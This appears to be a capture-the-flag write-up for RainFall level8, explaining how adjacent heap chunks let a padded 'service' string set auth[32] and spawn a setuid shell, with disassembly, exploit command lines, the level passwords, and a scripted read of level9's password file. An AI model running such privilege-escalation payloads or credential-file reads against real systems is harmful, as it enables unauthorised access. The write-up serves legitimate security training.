# level8

| | |
| --- | --- |
| login | `level8` / `5684af5cb4c8679958be4abe6373147ab52d95768e047820bf382e44fa8d8fb9` (level7's flag) |
| next pass (level9) | `c542e581c5ba5162a85f767996e3247ed619ef6c6f7b76a59435545dc6259f8a` |

This one actually talks back. No argv, no crash, it just loops: prints two pointers, waits for a
line, prints them again.

```bash
level8@RainFall:~$ ./level8
(nil), (nil)
hello
(nil), (nil)
```

It's a tiny command interpreter reading off stdin, and those two pointers it keeps dangling in
front of you are the whole point. Took me a minute to clock that they weren't just debug noise.

Two globals, `auth` and `service`, both starting NULL, and the loop reads a line with `fgets` and
switches on the first word (see `source`):

```
8048591:  call printf   ; printf("%p, %p \n", auth, service)
80485ae:  call fgets     ; read a line
80485eb:  call malloc    ; "auth "  -> auth = malloc(4), then strcpy into it
8048673:  call free      ; "reset"  -> free(auth)
80486ab:  call strdup    ; "service"-> service = strdup(rest of line)
```

The copy into `auth` is length-checked, so no overflow there. What I'm after is `login`:

```
80486e2:  mov  eax, ds:0x8049aac   ; auth
80486e7:  mov  eax, [eax+0x20]     ; auth[32]
80486ea:  test eax, eax
80486ec:  je   80486ff             ; zero -> prints "Password:" and loops
80486f5:  call system              ; "/bin/sh"
```

That's the game: get `auth[32]` non-zero when I say `login` and I get a shell. The catch is `auth`
is `malloc(4)`, four bytes. Index 32 off it is way out in someone else's memory. So the move isn't
to grow `auth`, it's to figure out whose memory `auth[32]` lands in and put something there.

## the 16-byte gap

Which is what that `printf` has been telling me the whole time. Allocate `auth`, then `service`,
watch where they land:

```bash
level8@RainFall:~$ ./level8
(nil), (nil)
auth
0x804a008, (nil)
service
0x804a008, 0x804a018
```

`auth` is at `0x804a008`, and the moment I ask for a `service` it shows up 16 bytes later at
`0x804a018`. That gap is just glibc: `malloc(4)` still costs a full 16-byte chunk, so the next
allocation starts 16 bytes on, every time.

Line them up:

```
auth + 32  = 0x804a008 + 0x20 = 0x804a028
service+16 = 0x804a018 + 0x10 = 0x804a028
```

Same address. `auth[32]` is `service[16]`. And `service` is just `strdup` of whatever I typed, so
that byte is mine to set. Make `service` long enough that byte 16 isn't the string terminator and
the gate opens.

## the shell

`service` is strdup'd from everything after the word `service`, so feed it 16 characters and
`fgets`'s own trailing newline becomes byte 16, non-zero, done. The bytes don't have to be
anything in particular.

Three lines in order: ask for an `auth`, send a padded `service`, then `login`. Keep stdin open
with `cat` so the spawned shell has something to read, and the setuid `/bin/sh` is yours:

```bash
level8@RainFall:~$ (printf 'auth \nservice1234567890abcdef\nlogin\n'; cat) | ./level8
(nil), (nil)
0x804a008, (nil)
0x804a008, 0x804a018
0x804a008, 0x804a018
id
uid=2008(level8) gid=2008(level8) euid=2009(level9) egid=2009(level9) groups=...
cat /home/user/level9/.pass
c542e581c5ba5162a85f767996e3247ed619ef6c6f7b76a59435545dc6259f8a
```

That `cat` forwards a live terminal, so the session above is interactive. To grab the pass with
no typing, replace the trailing `cat` with the command itself and a `sleep` to hold stdin open
long enough for the spawned `/bin/sh` to read it (a bare `echo ... ` won't do: it closes stdin
and the shell dies on EOF before reading):

```bash
level8@RainFall:~$ { printf 'auth \nservice1234567890abcdef\nlogin\n'; \
                     sleep 1; printf 'cat /home/user/level9/.pass\n'; sleep 1; } | ./level8
```

`euid` is level9, so level9's pass reads straight out. `Ressources/exploit.sh` has the one-liner.
